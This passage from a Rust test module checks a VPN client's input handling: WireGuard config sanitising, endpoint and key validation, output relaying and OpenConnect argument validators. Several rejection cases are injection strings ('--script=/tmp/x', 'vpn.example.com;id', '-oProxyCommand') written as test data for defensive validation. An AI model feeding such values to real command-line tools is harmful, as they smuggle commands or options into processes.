        ] {
            let conf = WG.replace("DNS = 1.1.1.1", bad);
            assert!(sanitize_wg(&conf).is_err(), "kabul edilmemeliydi: {bad}");
        }
        for good in [
            "Address = 10.8.0.2/24, fd00::2/64",
            "DNS = 10.8.0.1, corp.example.com",
            "MTU = 1420",
            "Table = off",
        ] {
            let conf = WG.replace("DNS = 1.1.1.1", good);
            assert!(sanitize_wg(&conf).is_ok(), "kabul edilmeliydi: {good}");
        }
        assert!(wg_value_ok("endpoint", "[2001:db8::1]:51820"));
        assert!(wg_value_ok("endpoint", "203.0.113.5:51820"));
        assert!(!wg_value_ok("endpoint", "[*]:51820"));
        assert!(!wg_value_ok("endpoint", "vpn.example.com"));
        assert!(!wg_value_ok("publickey", "kisa"));
    }

    #[test]
    fn relay_survives_invalid_utf8_and_long_lines() {
        // Geçersiz UTF-8 ve 64 KiB'tan uzun bir satırdan sonra da okuma EOF'a
        // kadar sürmeli; yoksa motor kapalı boruya yazıp SIGPIPE ile ölür.
        let mut child = Command::new("/bin/sh")
            .args(["-c", "printf '\\377\\376 latin\\n'; head -c 70000 /dev/zero | tr '\\0' a; echo; echo son"])
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let done = relay(&mut child);
        assert!(child.wait().unwrap().success());
        let deadline = Instant::now() + Duration::from_secs(5);
        while done.load(Ordering::SeqCst) < 2 && Instant::now() < deadline {
            thread::sleep(Duration::from_millis(20));
        }
        assert_eq!(done.load(Ordering::SeqCst), 2);
    }

    #[test]
    fn wg_name_is_valid_interface_label() {
        let n = wg_name("cok-uzun-bir-profil-kimligi-ornegi");
        assert!(n.len() <= 15 && n.starts_with("mg"));
        assert_eq!(n, wg_name("cok-uzun-bir-profil-kimligi-ornegi"));
    }

    #[test]
    fn openconnect_inputs() {
        assert!(valid_server("vpn.example.com"));
        assert!(valid_server("https://vpn.example.com:8443/group"));
        assert!(!valid_server("--script=/tmp/x"));
        assert!(!valid_server("vpn.example.com;id"));
        assert!(valid_pin(
            "pin-sha256:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU="
        ));
        assert!(valid_pin(&format!("sha256:{}", "a".repeat(64))));
        assert!(!valid_pin("pin-sha256:abc"));
        assert!(valid_group("Employees VPN"));
        assert!(!valid_group("-x"));
        assert!(!valid_host("-oProxyCommand"));
    }
}
